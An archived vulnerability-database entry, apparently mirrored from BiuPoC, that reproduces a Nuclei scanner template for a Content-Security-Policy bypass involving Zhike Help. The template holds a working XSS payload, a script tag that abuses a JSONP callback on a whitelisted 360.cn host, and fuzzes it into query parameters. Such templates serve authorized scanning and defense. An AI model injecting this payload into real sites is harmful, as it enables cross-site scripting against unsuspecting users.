---
title: 'zhike-help-csp-bypass: Content-Security-Policy Bypass - Zhike Help'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Zhike Help
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/zhike-help-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/6sWIi5884KqK2LxkzzTKmksjM_hAtBhNIF2FgFe3965LZvEuRND61qVwTjcYcFo4tVWmnXxGuEigF6kLHxUkZvmqqsZJxoP78WFEii9PI4Q-nTe8
references:
- https://s4e.io/tools/zhike-help-content-security-policy-bypass-scanner
---

# zhike-help-csp-bypass: Content-Security-Policy Bypass - Zhike Help

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6sWIi5884KqK2LxkzzTKmksjM_hAtBhNIF2FgFe3965LZvEuRND61qVwTjcYcFo4tVWmnXxGuEigF6kLHxUkZvmqqsZJxoP78WFEii9PI4Q-nTe8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Zhike Help
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: zhike-help-csp-bypass

info:
  name: Content-Security-Policy Bypass - Zhike Help
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,zhike-help,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "zhike.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: zhike_help_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://zhike.help.360.cn/api/v1/robotWindow?callback=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "zhike_help_csp_xss == true"
# digest: 4b0a00483046022100f3314a5f25725d94e77e28bf1690c57a4fe5bf146fe7dad2b88e15213ea2f947022100b3da982572899c27841ebdb2971aeaeff72e1a2c080ea3e9b295125d4ade8033:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zhike-help-csp-bypass-content-security-policy-bypass-zhike-help.yaml`](../../pocs/2025/2025_zhike-help-csp-bypass-content-security-policy-bypass-zhike-help.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/zhike-help-csp-bypass.yaml
- https://s4e.io/tools/zhike-help-content-security-policy-bypass-scanner
